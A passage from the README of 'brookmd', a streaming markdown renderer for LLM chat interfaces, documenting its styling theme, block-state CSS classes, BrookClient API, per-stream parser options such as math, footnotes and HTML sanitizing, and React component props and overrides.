an **inert, label-only anchor**: the label text inside an `<a>` with no `href`
(the half-typed URL never flashes on screen), marked so you can style it:

```html
<a data-brook-pending="" target="_blank" rel="noopener noreferrer nofollow">Earnings Call</a>
```

An anchor without an `href` gets **no default link styling** from the browser, so
without a rule for the marker the link would "pop" blue only when the URL
completes. The bundled theme (`import "brookmd/styles.css"`) already styles it;
if you bring your own CSS, copy this:

```css
.brook-md a[data-brook-pending] {
  color: var(--brook-accent, #0969da); /* match your settled link's resting style */
  cursor: default;                    /* not clickable yet */
}
```

The moment the closing `)` arrives, the `href` appears and `data-brook-pending`
is dropped — committed and finalized output never carry the marker, and the
finished block is byte-identical to a one-shot parse. Two composition notes:
`urlTransform` runs only on a real `href`, so it never sees a half-streamed URL
prefix — only the complete one (it may run again on re-renders while the
surrounding block is still open); `decorators` skip text
inside `<a>` by default (`skipInside`), pending or not.

## Styling

brookmd emits semantic HTML under a `.brook-md` root and **ships no CSS by
default** — bring your own design system, or opt into the bundled theme:

```ts
import "brookmd/styles.css";
```

It gives good-looking output out of the box, **including the built-in syntax
highlighter's colors** (without any CSS, `highlight()` renders uncolored). The
theme is scoped to `.brook-md`, zero-runtime, and **does not change the rendered
HTML** — skip the import and nothing is styled.

> **Next.js Pages Router:** `brookmd/styles.css` is global CSS, which the Pages
> Router only allows importing from `pages/_app`. Import it there (App Router and
> other bundlers can import it from any component). Or skip it and bring your own
> `.brook-md` styles.

Re-theme by overriding a few CSS variables; it's light by default and switches to
dark automatically via `prefers-color-scheme`, or when an ancestor carries
`.dark` / `data-theme="dark"` (`.light` / `data-theme="light"` for the reverse).
Force a mode on the root with `class="brook-md brook-dark"` or `brook-light`:

```css
.brook-md {
  --brook-accent: #7c3aed;   /* links */
  --brook-bg-code: #faf7ff;  /* code background */
  --brook-t-kw: #c026d3;     /* syntax: keywords (also --brook-t-str/num/com/fn/ty/…) */
}
```

The theme puts back the list markers that a CSS reset removes, in lists that markdown
writes. A list with a class (`list-none`, `list-disc`) keeps its own style, and so does
every list inside a component override. For markers in an override's `children`, wrap
them in `<div className="brook-block">`.

### What the theme covers

Document elements, the highlighter's token colours (`.t-kw`, `.t-str`, …), the
pending-link marker — and *(since 0.30.0)* block spacing via `.brook-block` plus
the chrome the renderers emit: the code-block header and its controls
(`.brook-code-header`, `.brook-code-lang`, `.brook-code-copy`,
`.brook-code-streaming-pill`, `.brook-code-body`), the math and mermaid slots
(`.brook-math-*`, `.brook-mermaid-*`), GitHub-style alerts (`.markdown-alert*`),
and the footnote section. Writing your own CSS instead? Those are the class names
to target.

### Block-state classes

Every block the generic renderer emits is wrapped in a state-carrying element,
and these names are a **stable styling contract** — React, the DOM mount, and
the server renderer all emit the same ones:

| Class | Where | Means |
|---|---|---|
| `brook-md` | root | always present; `className` is appended to it |
| `brook-block` | every block wrapper | — |
| `brook-block-<kind>` | every block wrapper | the lowercased block kind: `brook-block-paragraph`, `brook-block-codeblock`, `brook-block-table`, `brook-block-mathblock`, … |
| `brook-open` | the streaming tail block | still growing — its HTML may change on the next patch |
| `brook-speculative` | a block closed by inference | may still be revised |
| `brook-streaming` | the code / math / mermaid slot | that renderer's own still-arriving state |
| `brook-bottom-anchor` | the `stickToBottom` sentinel | — |
| `brook-deferred` | root, while `deferTail` is deferring | — |

Use them to gate anything that must not run on half-arrived content — a KaTeX or
Mermaid pass skips `.brook-open` / `.brook-streaming` (see the [KaTeX
recipe](#math-with-katex)) — and to style the tail differently from settled text.

### Streaming caret

The theme ships an **opt-in** caret that follows the streaming tail. Add the
`brook-caret` class to the root; nothing else changes, and the rendered HTML is
identical with or without it:

```tsx
<BrookMarkdown client={client} className="brook-caret" />
```

```ts
mountBrookMarkdown(client, el, { className: "brook-caret" });
```

It is a `::after` bar on the last text element inside the `brook-open` block, so
exactly one caret is on screen. Code, math, and mermaid fences don't get one —
they already show a "streaming" pill. Retint it with `--brook-caret`, and it
stops blinking under `prefers-reduced-motion`. Bringing your own CSS? The
[block-state classes](#block-state-classes) are all it is built from.

### Fade new text in — `reveal`

*Since 0.32.0.* Off by default. `reveal` makes words fade in as they arrive, over 300 ms:

```tsx
<BrookMarkdown client={client} reveal />
```

It has the same name everywhere: a prop in React, Vue and Solid, an option of
`mountBrookMarkdown` and the Svelte action, and an attribute of `<brook-markdown reveal>`.
It needs no stylesheet.

- **Only new text fades.** Text that was on screen stays as it is when its block is
  rendered again or closes. So does text that was there when the component mounted, and a
  finished document that arrives whole. When one update rearranges a block and adds to it,
  what it adds appears at once.
- **The document is the same with it on or off.** The fade is painted with the CSS Custom
  Highlight API, over ranges of text, so there are no extra elements, nothing moves, and
  copying and screen readers are unaffected. Each word fades to its own color, links and
  dark mode included.
- **What fades is text.** Code blocks, math and diagrams appear as they do without it. In
  lists, tables and inline code, the bullet, the borders and the background are there at
  once and the text fades.
- **Where it does nothing:** on the server, with `prefers-reduced-motion: reduce`, in a
  hidden tab, and in a browser without the API (it is in Chrome and Edge 105, Safari 17.2
  and Firefox 140, and `color-mix()`, which it also needs, in Chrome and Edge 111). Text
  just appears.
- **Cost.** The code is a separate file that is loaded only when the option is on
  (`brookmd/standalone` is one file, so it always carries it, about 3 kB). With
  it on, each update costs roughly 2 to 3 ms more of main-thread time while text is
  streaming (measured in desktop Chromium on a 30 KB answer arriving in 750 updates).
  With it off there is no extra work.

### Tailwind / design systems

Two hooks, no wrapper components: `className` on the root, and the **element
path** of the [`components`](#custom-components--overrides) map for everything
inside a block. Overrides apply to the OPEN (streaming) block too, so the tail is
styled the whole way down instead of popping into place when it settles:

```tsx
import { BrookMarkdown, type Components } from "brookmd";

// HOIST it (module scope) or memoize. A fresh object each render busts the
// per-block memo, so every block re-parses on every patch — the single most
// expensive mistake you can make with this API.
const components: Components = {
  p: (p) => <p className="my-3 leading-7" {...p} />,
  ul: (p) => <ul className="my-3 list-disc pl-6" {...p} />,
  ol: (p) => <ol className="my-3 list-decimal pl-6" {...p} />,
  li: (p) => <li className="my-1" {...p} />,
  a: (p) => <a className="text-sky-600 underline underline-offset-2" {...p} />,
  h1: (p) => <h1 className="mt-6 text-2xl font-semibold" {...p} />,
  h2: (p) => <h2 className="mt-5 text-xl font-semibold" {...p} />,
  h3: (p) => <h3 className="mt-4 text-lg font-semibold" {...p} />,
  table: (p) => <table className="w-full border-collapse text-sm" {...p} />,
  code: (p) => <code className="rounded bg-slate-100 px-1 py-0.5" {...p} />,
  blockquote: (p) => <blockquote className="border-l-4 pl-4 italic" {...p} />,
};

<BrookMarkdown client={client} components={components} className="text-slate-900" />;
```

> **Using `@tailwindcss/typography`? Skip the theme import.** `.brook-md` is a
> plain `<div>`, so `class="prose brook-md"` works — but `brookmd/styles.css`
> resets `.brook-md > *` margins and sets its own type scale, which fights
> `prose`'s spacing. Pick one: the theme, or `prose` plus the token-colour
> variables (`--brook-t-kw`, …) if you still want the built-in highlighter's
> colours.

## Public API

### All entry points

Every subpath is independently importable; you pay only for what you import.

| Entry | What it is |
|---|---|
| `brookmd` | the common surface: `BrookClient`, `BrookPool`, `getDefaultPool`, `sourceFingerprint`, `BrookMarkdown`, `useBrookStream`, `useBrookMarkdownString`, `chatDefaults`, `createUrlPolicy`, `highlight`, `registerLanguage`, `supportedLangs`, `htmlToReact`, `parseTrustedHtml`, `safeUrl`, `wrapLink` + the types (re-exports React, so it pulls `react`) |
| `brookmd/client` | framework-free core — `BrookClient`, `BrookPool`, `getDefaultPool`, `sourceFingerprint`, `chatDefaults`, `createUrlPolicy`, `applyPatch`, `emptyBlockStore` |
| `brookmd/react` | `BrookMarkdown`, `useBrookStream`, `useBrookMarkdownString`, `chatDefaults`, `createUrlPolicy`, `blockKindProps`, `blocksEqual` |
| `brookmd/stream` | `textDeltas`, `smoothStream`, `smoothText` — [LLM event streams](#llm-event-streams) and [pacing](#even-pacing) |
| `brookmd/stream/react` | `useSmoothText` |
| `brookmd/enhance` | `enhance`, `katexEnhancer`, `mermaidEnhancer`, `tableToolbar`, `codeToolbar`, `confirmLinks`, `tableToRows`, `toCsv`, `toTsv`, `toMarkdownTable` — [math, diagrams and table buttons](#math-diagrams-and-table-buttons--brookmdenhance), [code buttons](#code-buttons--codetoolbar), [asking before a link opens](#asking-before-a-link-opens--confirmlinks) |
| `brookmd/enhance/react` | `Enhance` |
| `brookmd/server` | worker-free, **React-free** one-shot: `initBrook`, `initBrookSync`, `isBrookReady`, `renderToString`, `parseToBlocks`, `chatDefaults`, `createUrlPolicy` |
| `brookmd/server/react` | `BrookMarkdownStatic` — hookless, RSC-safe |
| `brookmd/dom` | `mountBrookMarkdown`, `tailOpenBlockId`, `createUrlPolicy`, and `MOUNT_OPTION_KEYS` / `pickMountOptions` for writing a binding |
| `brookmd/element` | `defineBrookMarkdown` (the `<brook-markdown>` Web Component), `parseTriBool` |
| `brookmd/element/jsx` | types only: `<brook-markdown>` in React TSX |
| `brookmd/standalone` | one file for a `<script type="module">`: registers `<brook-markdown>` and exports `BrookClient`, `BrookPool`, `getDefaultPool`, `mountBrookMarkdown`, `defineBrookMarkdown`, `chatDefaults`, `createUrlPolicy` |
| `brookmd/in-process` | `createInProcessPool`, `createInProcessWorker` — parse without a Web Worker |
| `brookmd/vue` · `brookmd/svelte` · `brookmd/solid` | the framework bindings |
| `brookmd/highlight` | `highlight`, `supportedLangs`, `registerLanguage` *(since 0.30.0)* |
| `brookmd/languages` | 18 more languages for the highlighter: `dart`, `elixir`, `graphql`, `haskell`, `hcl`, `ini`, `lua`, `makefile`, `nix`, `perl`, `powershell`, `protobuf`, `r`, `scala`, `scss`, `svelte`, `vue`, `zig`, and `registerAllLanguages` |
| `brookmd/html-to-react` | `htmlToReact`, `parseTrustedHtml`, `wrapLink`, `safeUrl` — render one block's HTML to a React tree yourself |
| `brookmd/block-props` | `blockProps`, `extractLang`, `htmlAttrs` — the framework-neutral block→props mapping the DOM renderer uses |
| `brookmd/worker-core` | `WorkerCore` — the worker's state machine, for hosting the parser in your own worker/runtime |
| `brookmd/types` | every type, value-free (`Block`, `ParserConfig`, `RenderMetrics`, `ListItemData`, `LinkClickInfo`, the wire types, …) |
| `brookmd/styles.css` | the optional theme |

### `BrookClient`

```ts
class BrookClient {
  constructor(options?: {
    pool?: BrookPool;
    config?: ParserConfig;
    onError?: (err: { message: string; fatal?: boolean }) => void; // worker/parse + WASM-init errors
    onBlock?: (block: Block) => void;                 // fires once per block as it commits
    coalesce?: boolean;                               // one rAF-scheduled notify per frame (default false)
    recovery?: boolean;                               // auto-heal a transient worker death (default true)
  });
  get failed(): Error | null;                       // terminal worker failure, else null (null through heals)
  append(chunk: string): void;                      // queue text for parsing
  pipeFrom(                                         // read → append → finalize
    src: ReadableStream<Uint8Array> | Response | AsyncIterable<string>,
    opts?: { signal?: AbortSignal },                // abort to supersede (no finalize)
  ): Promise<void>;
  finalize(): void;                                 // mark stream complete
  setContent(                                       // drive from a controlled full string
    full: string,                                   // diffs vs last: prefix → append delta; else seamless
    opts?: { done?: boolean },                      //   reset+reparse (view held, unchanged blocks keep identity)
  ): void;                                          // done:true → finalize
  reset(): void;                                    // wipe and reuse
  destroy(): void;                                  // free this stream's parser
  reattach(): void;                                 // re-register after destroy() (StrictMode double-mount)
  whenReady(): Promise<void>;                       // resolves once WASM loaded; rejects on init failure
  subscribe(listener: () => void): () => void;      // React-friendly store
  getSnapshot(): Block[];                           // ordered current blocks
  getPersistable(source?: string): PersistableSnapshot;     // capture the rendered doc as JSON
  hydrate(                                                  // restore it: no worker, no parse
    snapshot: PersistableSnapshot,
    opts?: { source?: string },                             // source ⇒ a live thread can resume
  ): void;
  outline(): { level: number; text: string; id: number }[]; // heading table-of-contents (works mid-stream)
  toPlaintext(): string;                            // rendered document as plain text (search / summaries)
  getMetrics(): { bytes, patches, totalParseMs, throughputKBs,
                   retainedBytes, wasmMemoryBytes, ... };
}
```

`pipeFrom` takes a `fetch` response and reads, appends, and finalizes for you. An LLM
event stream is [decoded to its text](#llm-event-streams):

```ts
const client = new BrookClient();
const response = await fetch("/api/chat");
if (!response.ok) throw new Error(`HTTP ${response.status}`); // or its body is rendered
await client.pipeFrom(response); // streams the body in, then finalizes
```

Pass `onError` to be notified of worker/parse errors and a fatal WASM-init
failure (`{ fatal: true }`); without it, errors are only `console.error`'d and a
load failure surfaces as a rejected `whenReady()`. Pass `onBlock` to run a side
effect each time a block commits (e.g. lazy-highlight a finished code block).

Pass **`coalesce: true`** to collapse every patch that lands inside one frame
into a single `requestAnimationFrame`-scheduled notification, so a
`useSyncExternalStore` consumer renders at most once per frame instead of once
per patch. It is lossless (committed blocks are reference-stable, so only
superseded tail renders are skipped), the finalize patch always flushes
synchronously, and it degrades to synchronous emits where `requestAnimationFrame`
is unavailable (SSR, tests). The React hooks that own a client
(`useBrookStream` / `useBrookMarkdownString`) already set it; a client you
construct yourself defaults to `false`.

**`reattach()`** re-registers a client with the pool after `destroy()`. It exists
for React StrictMode's dev double-mount (destroy on the simulated unmount, then
the SAME instance remounts) — apps don't normally call it, and it is a no-op
while still attached.

A **transient worker death** heals invisibly by default: if a worker dies
mid-stream (e.g. a stale hashed worker URL 404s after a redeploy), the client
buffers the driven document, re-acquires a fresh worker, and re-feeds it once —
the view stays on screen and `onError` does **not** fire. Only if the replacement
also dies does `onError` get `{ fatal: true }` and `client.failed` become the `Error`
(it is `null` while healthy and through a successful heal).

When workers cannot start at all, the pool waits between attempts, 1 second at first
and up to 30, and keeps trying for about 3 minutes while a message is waiting; after
that, any use of the pool tries again. `client.failed` therefore can go back to `null`
after a fatal error, if a worker starts later and the message renders. Set `recovery: false` to disable the buffer and auto-recovery
(a fatal death is then immediately terminal) — worth it for memory-sensitive,
very large documents where retaining the full source is undesirable.

#### Per-stream config

```ts
const client = new BrookClient({
  config: {
    gfmAutolinks: true,   // bare www./http(s):// URLs + emails → links (default true)
    gfmAlerts: true,      // > [!NOTE] → callouts (default true)
    gfmTagfilter: false,  // GFM disallowed raw HTML: escape <script>/<title>/… under unsafeHtml (default false)
    gfmFootnotes: true,   // [^1] + [^1]: → footnote section (default false)
    footnoteIdPrefix: "m1", // put this in footnote ids, so messages don't share them (default "")
    gfmMath: true,        // $…$ / \(…\) inline + $$…$$ / \[…\] display math (default false)
    dirAuto: true,        // per-block dir="auto" for RTL/bidi text (default false)
    softBreaks: true,     // a single \n renders as <br> (the chat convention; default false)
    cjkFriendly: true,    // emphasis and bare URLs beside Chinese/Japanese/Korean text (default false)
    lenientLists: true,   // marker + 6+ SPACES → item text, not indented code (default false)
    a11y: true,           // task-list <label> + <th scope="col"> a11y markup (default false)
    unsafeHtml: false,    // pass raw HTML through (default false — keep it false for untrusted input)
    componentTags: ["Thinking", "Callout"], // BLOCK custom tags w/ markdown inside (default none)
    inlineComponentTags: ["tik", "cite"],   // INLINE custom tags (chips/citations) w/ markdown inside (default none)
    htmlAllowlist: ["br", "sub", "sup"],    // safe raw-HTML sanitizer: [] = allow all but dangerous; list = only those (default off)
    dropHtmlTags: [],                        // tags removed entirely (comments always dropped when sanitizing; default off)
    htmlAttributes: false,                   // rendered raw tags lose their attributes (default true: kept, minus the dangerous ones)
    blockHtml: true,                         // extend the sanitizer to BLOCK raw HTML (<details>…); needs a list above (default false)
    allowSchemes: ["file"],                  // un-block a default-blocked URL scheme (default none — see "Security")
    blockData: true,      // opt-in structured kind.data per block (default false — see "Structured block data")
    retainCommittedHtml: false, // keep committed HTML inside the parser too (default false on the streaming path)
  },
});
```

Omitted fields use the defaults above, so `new BrookClient()` is unchanged.
Config is applied when the stream's parser is created and is **immutable** for
that stream (`reset()` keeps it; use a new client for different flags).

When to enable each flag:

- `gfmAutolinks` — on by default. Leave it on unless you want strict CommonMark.
- `gfmAlerts` — on by default. Leave it on unless you want strict CommonMark.
- `gfmMath: true` — when your LLM emits `$…$` or `$$…$$` (or LaTeX `\(…\)` /
  `\[…\]`). brookmd emits KaTeX-ready markup; you bring the KaTeX pass (or
  `components.MathBlock`).
- `gfmFootnotes: true` — when your input uses `[^1]` references and `[^1]:`
  definitions. Off by default; see the footnote streaming caveat below.
- `footnoteIdPrefix: "m1"` — when several documents share a page, as in a chat. Each
  numbers its notes from 1, so without a prefix a link jumps to the first document's
  note. Ids become `fn-m1-1` and `fnref-m1-1` (`fnref-m1-1_2` for a second reference).
  Only `[A-Za-z0-9_-]` is kept, up to 64 characters.
- `cjkFriendly: true` — for Chinese, Japanese and Korean. CommonMark expects spaces
  around `**`, which such text does not have, so `**注意：**请` shows its asterisks. This
  makes `**`, `*` and `~~` work there (`_` and `__` stay literal inside a word) and ends
  a bare URL at punctuation like `。`. Text without such characters or curly quotes
  renders the same.
- `dirAuto: true` — when content can be RTL / mixed-direction. Emits per-block
  `dir="auto"` so the browser detects direction independently per block.
- `lenientLists: true` — when your LLM over-indents after a list marker. Strict
  CommonMark (§5.2) says a marker followed by **5 or more** columns of
  whitespace starts an indented code block, so a model writing
  `-       const value = 1;` renders as a `<pre><code>` block instead of a list
  item. This flag raises that cutoff to **6 columns of literal spaces**: at 6+
  the padding is absorbed into the item's content column and the text renders
  as the item's own markdown (inline formatting, links, and nested lists all
  parse normally). Off by default, so strict-CommonMark output is unchanged.

  Four cases stay strictly conformant **by design** — the flag is deliberately
  narrow, not a general "fix my indentation" pass:

  | Input | Stays | Why |
  | --- | --- | --- |
  | `-` + exactly 5 spaces | code block | 5 columns is the §5.2 boundary itself; relaxing it would swallow genuine one-space-past-the-minimum code |
  | `` - ```js `` (fence on the marker line) | fenced code | the marker line opens a real fence — there is no over-indentation to undo |
  | `-` then code indented on a **later** line | code block | the decision reads only the marker's own line; a later-line indent is unambiguous authored code |
  | `-\t\tfoo` (tab padding) | code block | tab padding is a deliberate authoring choice, unlike model over-indentation which is always literal spaces |

  Excluding tabs is what keeps the divergence from CommonMark down to a single
  spec example (274, `1.` + 6 spaces). Everything else in the 652-example suite
  renders identically with the flag on or off; the conformance suites
  themselves run in strict mode and are unaffected.

  The rule is a pure per-line comparison made when the marker is first scanned,
  so it costs no lookahead and no re-parse while streaming.
- `a11y: true` — opt-in accessibility markup that deviates from strict GFM
  byte-output: wraps task-list checkboxes in a `<label>` (screen-reader
  association) and adds `scope="col"` to table headers. Off by default so
  conformance output stays exact.
- `unsafeHtml: true` — only when rendering trusted HTML. For untrusted /
  LLM-produced HTML, pair this with `<BrookMarkdown sanitize={…} />` (DOMPurify or
  similar — see [Security](#security)).
- `gfmTagfilter: true` — the GFM "Disallowed Raw HTML" extension, for use with
  `unsafeHtml`: the nine disallowed tags (`<title>`, `<textarea>`, `<style>`,
  `<xmp>`, `<iframe>`, `<noembed>`, `<noframes>`, `<script>`, `<plaintext>`) get
  their leading `<` escaped so they display as text instead of taking effect —
  opening and closing forms, any case, in blocks and inline. Off by default
  (strict CommonMark passes them through under `unsafeHtml`); it's a tag
  denylist, **not** a sanitizer — untrusted input still wants `sanitize`.
- `componentTags: ["Thinking", …]` — when your LLM emits **block** custom tags
  like `<Thinking>…</Thinking>` (on their own line) and you want their inner
  content parsed as markdown and dispatched to a React component. Safe without
  `unsafeHtml` (attributes are sanitized; allowlisted tags only).
- `inlineComponentTags: ["tik", …]` — same idea for **inline** custom elements
  that sit inside a paragraph, heading, list item, or **table cell** (ticker
  chips, citations, `@mentions`). See [Inline component tags](#inline-component-tags).
- `htmlAllowlist` / `dropHtmlTags` — render a **safe subset of raw HTML** (e.g.
  `<br>`, `<sub>`, `<sup>`) natively without `unsafeHtml`, drop specific tags, and
  drop HTML comments. See [Safe raw HTML](#safe-raw-html).
- `htmlAttributes: false` — render those tags without attributes. Use it for model or
  user text in an app with utility CSS (see the same section). `chatDefaults` sets it.
- `blockHtml: true` — extend that sanitizer to **block-level** raw HTML, so a
  `<details><summary>…</summary>…</details>` block renders as real elements
  instead of an escaped code block. Needs one of the two lists above to be set;
  `<script>`/`<pre>`/`<style>`/`<textarea>` blocks stay escaped. See
  [Block-level raw HTML](#block-level-raw-html-blockhtml).
- `allowSchemes: ["file"]` — un-block a URL scheme brookmd blocks by default,
  for privileged hosts (Electron, extensions) that intercept link clicks instead
  of navigating. Script-executing schemes can never be re-enabled. See
  [Un-blocking a scheme](#un-blocking-a-scheme--allowschemes).
- `retainCommittedHtml: true` — keep every committed block's rendered HTML
  **inside the parser** as well. Off on the streaming path, which is what you
  want: the client receives each committed block exactly once and stores it
  itself, so a second copy in WASM serves nobody — dropping it roughly halves a
  long stream's `getMetrics().retainedBytes`, and the wire is byte-identical
  either way. Turn it on only if something reads the whole rendered document back
  out of the parser. The server renderers (`renderToString` / `parseToBlocks`) do
  exactly that and pin it on regardless of what you pass.

The React Native, Kotlin, Swift and C bindings have `cjkFriendly`, `footnoteIdPrefix`,
`htmlAttributes` and `retainCommittedHtml` since 0.32.0 (there, `retainCommittedHtml`
defaults to `true`). In React Native that means `brookmd-react-native` 0.1.11 or later;
earlier versions ignore them without a warning. Rebuild the app when you upgrade that
package: new JS on an older native build cannot create a parser at all. The Flutter
scaffold does not have these options yet.

**Footnotes** (`gfmFootnotes`) work in streaming with one honest caveat: a
`[^1]` reference renders speculatively the moment it's seen (committed blocks
can't re-render), and the footnote **section is emitted at finalize**. So a
reference whose definition never arrives links to an empty note in that section.
Multiple references to
the same footnote each get a **unique id** (`fnref-N`, `fnref-N-2`, …) and the
definition lists **one backref per reference**. Remaining v1 limits:
single-block definitions (no continuation-indent / multi-paragraph) and no
nested footnotes. The section uses GitHub-style markup
(`<section class="footnotes">`, `<sup class="footnote-ref">`).

**Math** (`gfmMath`) recognizes both delimiter families LLMs emit — `$…$` /
`$$…$$` and LaTeX `\(…\)` / `\[…\]`. Inline math renders to
`<span class="math math-inline">…</span>`, display math to
`<div class="math math-display">…</div>` (and inline display to a `math-display`
span), each carrying the **HTML-escaped LaTeX as its text content** — exactly
what [KaTeX](https://katex.org)'s auto-render expects. brookmd
stays **zero-dep**: it produces the KaTeX-ready markup and never processes the
body as markdown; you bring the KaTeX pass (or override `components.MathBlock`,
which receives the raw LaTeX as `text`). Single `$` uses the **pandoc rule** so
prose and currency stay literal — the opener needs a non-space to its right, the
closer a non-space to its left and no digit after it, so `$5 and $10` is **not**
math. Only the next `$` can close an opener, and a body that starts with a digit, reads
as prose and runs into a letter is not math either, so `costs $20 and $x = 3$ shirts` has
one formula, `x = 3`. While a `$` is still unclosed it shows as math only once what
follows looks like TeX, so a price or `$HOME` does not flicker. It is still a guess: a
model that writes both prices and math should escape prices as `\$5`. A `$$`/`\[` block is **blank-line tolerant** (multi-line `\begin{aligned}…`
stays one block) and renders incrementally while streaming, like a code fence. Text
after its closing `$$` on the same line becomes a paragraph of its own.
Off by default (so `$` in plain prose is untouched) — enable it per stream when
your model emits LaTeX.

**Bidirectional text** (`dirAuto`) emits `dir="auto"` on each block-level text
element (`p`, `h1`–`h6`, `blockquote`, `ul`/`ol`/`li`, `table`), so the browser
runs the Unicode bidi algorithm **per block** — an Arabic/Hebrew paragraph
renders RTL while the English one beside it stays LTR, with no JS direction
detection. Code blocks never get it (code is always LTR). This is the per-block
model GitHub uses; it's the right fix for the common failure mode of detecting
one direction for a whole mixed-language document. Off by default (strict
CommonMark output is unchanged); turn it on for RTL or mixed-direction content.

### `BrookMarkdown` (React)

Subscribes to a `BrookClient`, renders each block keyed by its stable parser-assigned ID. Memoized so unchanged blocks never re-reconcile.

```tsx
<BrookMarkdown client={client} />
```

The root element accepts opt-in `className` (appended to the always-present
`brook-md` root class), `id`, `role`, and `aria-live` / `aria-atomic`. Set
`aria-live="polite"` to make the output a live region so screen readers announce
streamed content as it settles — `polite` coalesces rapid updates and does **not**
read every token. The same options exist on the DOM mount
(`mountBrookMarkdown(client, el, { ariaLive: "polite" })`), covering the Web
Component and the Vue/Svelte/Solid adapters.

#### Props

One of `client`, `stream` or `content` (or text children) is required. If several have a
value, the first in that order wins.

| Prop | Type | Default | What it does |
|---|---|---|---|
| `client` | `BrookClient` | — | A client you own and drive; the component never destroys it. |
| `stream` | `Response \| ReadableStream<Uint8Array> \| AsyncIterable<string> \| null` | — | The component owns a client and reads the stream into it. Keep its identity stable. `null` renders nothing yet, or stops reading. |
| `content` | `string \| null` | — | The whole markdown so far. Only the added text is parsed. |
| `children` | text | — | The same as `content`, which wins. Strings and numbers, so `# Hi {name}` works; elements are ignored. |
| `streaming` | `boolean` | — | With `content`: pass `false` once the text is final. Never inferred. |
| `config` | `ParserConfig` | — | [Per-stream config](#per-stream-config) for `stream` and `content`, read once at mount. `streamConfig` is an alias. |
| `onError` | `(err: Error & { fatal?: boolean }) => void` | `console.error` | With `stream` and `content`: the source failed, a parse error, or a dead worker (`fatal`). `onStreamError` is an alias. A `client` reports to its own `onError`. |
| `fallback` | `ReactNode` | — | Shown until the first block arrives, on the server too — see [Server-rendered history](#server-rendered-history--fallback). |
| `components` | `Components` | — | [Overrides](#custom-components--overrides). **Hoist it.** |
| `decorators` | `Decorator[]` | — | [Inline text decorators](#inline-text-decorators). **Hoist it.** |
| `urlTransform` | `UrlTransform` | — | Rewrite or block URLs; the output is re-sanitized. See [`createUrlPolicy`](#images-and-links-can-leak-data--createurlpolicy). **Hoist it.** |
| `sanitize` | `(html: string) => string` | — | Runs on every block's HTML **including the open tail**. **Hoist it.** |
| `streamingHighlight` | `boolean \| "wavefront" \| "eager"` | `"wavefront"` | [Where the colour front sits](#where-the-colour-front-sits-wavefront-default-vs-eager). |
| `reveal` | `boolean` | `false` | Fade new text in as it streams — [details](#fade-new-text-in--reveal). *(since 0.32.0)* |
| `virtualize` | `boolean` | `false` | `content-visibility: auto` on closed blocks — [long documents](#long-documents--virtualize). |
| `stickToBottom` | `boolean` | `false` | Emits the scroll-snap anchor — [stick to bottom](#stick-to-bottom-while-streaming--sticktobottom). |
| `deferTail` | `boolean` | `false` | Route the block list through React's `useDeferredValue`, so a burst of patches can yield to higher-priority updates; the root carries `brook-deferred` while a deferred render is in flight. Commit timing only — output is unchanged. rAF coalescing (`coalesce`) is the preferred way to absorb patch bursts. |
| `childMemo` | `boolean` | `false` | On an OPEN block, reuse the React nodes of top-level children whose HTML hasn't changed and re-parse only the new trailing content. Applies only when `components`/`sanitize` route the block off the `innerHTML` fast path; byte-identical either way. Worth it for a long, slowly growing streamed block under a custom map. |
| `className` / `id` / `role` | `string` | — | Set on the root; `className` is appended to `brook-md`. |
| `aria-live` / `aria-atomic` | `"off" \| "polite" \| "assertive"` / `boolean` | off | Live-region attributes — see [Accessible chat](#accessible-chat). |
| `onLinkClick` | `(event, link) => void` | — | Delegated link clicks — see [Intercepting link clicks](#intercepting-link-clicks--onlinkclick). *(since 0.30.0)* |
| `onRenderMetrics` | `RenderMetricsHook` | — | Fires once per ACTUAL block render with `{ renderCount, speculativeToggleCount, lastRenderMs, kind }` — render-churn instrumentation; a committed block that memo-skips never fires. Zero cost when omitted. **Hoist it.** |
| `onBlockError` | `(error, info) => void` | — | Per-block error boundary hook — see [`onBlockError`](#onblockerror). **Hoist it.** |

#### Accessible chat

Make the assistant's message a polite live region and mark it busy while it
streams:

```tsx
<div role="log" aria-live="polite" aria-busy={streaming}>
  <BrookMarkdown client={client} />
</div>
```

- `aria-live="polite"` announces content as it settles rather than reading every
  token. Put it on the container you own (as above) or on the root via the
  `aria-live` prop — one live region, not both.
- Turn on `a11y: true` in the [per-stream config](#per-stream-config): task-list
  checkboxes get a `<label>` (so the checkbox and its text are associated) and
  table headers get `scope="col"`.
- Flip `aria-busy` back to `false` when the stream finalizes, so assistive tech
  knows the message is complete. Where focus goes when a message lands is your
  app shell's decision, not the renderer's.

#### Custom components / overrides

Pass a `components` map to replace how elements render. Keys come in **two
namespaces**:

```tsx
import { useMemo } from "react";
import { BrookClient, BrookMarkdown, type Components } from "brookmd";

function Message({ client }: { client: BrookClient }) {
  // Memoize (or hoist to module scope). A fresh object every render busts
  // BrookMarkdown's block memo, so every block re-parses on every patch.
  const components: Components = useMemo(
    () => ({
      // tag-level (lowercase HTML names) — applied inside a block's HTML
      table: (props) => <table className="rounded border" {...props} />,
      a: (props) => <a target="_blank" rel="noreferrer" {...props} />,
      h1: "h2", // a string value just swaps the tag

      // block-kind (capitalized BlockKindTag) — replaces the whole block
      CodeBlock: ({ text, language, open }) => (
        <MyCodeBlockWithCopyButton code={text} lang={language} streaming={open} />
      ),

      // GitHub alerts (`> [!NOTE]` / `[!TIP]` / `[!WARNING]` / `[!CAUTION]` /
      // `[!IMPORTANT]`) — swap in your own callout component. The alert kind
      // is on `block.kind.data.kind`; `html` is the rendered inner body.
      Alert: ({ block, html }) => (
        <MyCallout kind={(block.kind.data as { kind: string }).kind}>
          <div dangerouslySetInnerHTML={{ __html: html }} />
        </MyCallout>
      ),
    }),
    [],
  );
  return <BrookMarkdown client={client} components={components} />;
}
```

**Tag-level** keys (`table`, `thead`, `tr`, `td`, `a`, `code`, `pre`, `h1`–`h6`,
`ul`, `ol`, `li`, `blockquote`, `p`, `img`, `del`, `input`, `hr`, …) replace that
element wherever it appears. The component receives the element's parsed
attributes (with `class`→`className` and `style` as an object) plus `children`.

**Block-kind** keys (`CodeBlock`, `Mermaid`, `MathBlock`, `Alert`, `Paragraph`,
`Heading`, `List`, `Blockquote`, `Table`, `Rule`, `Html`) replace the entire
block. The component receives [`BlockComponentProps`](#types): `{ block, html,
open, speculative }`, plus `text`/`language` for code/math blocks — and `meta`,
the rest of a fence's info string (```` ```ts title="src/main.ts" ````), for a
filename header (the alert type is at `block.kind.data.kind`).

> **One map, two prop contracts — the single biggest footgun.** The keys above
> are looked up by TWO dispatchers. The block-kind dispatcher passes
> `BlockComponentProps` (with `block`); the element dispatcher, which is what
> makes `a` / `code` / `table` overrides work, passes **the element's attributes
> and `children` only — no `block`**. The same name can hit both: an
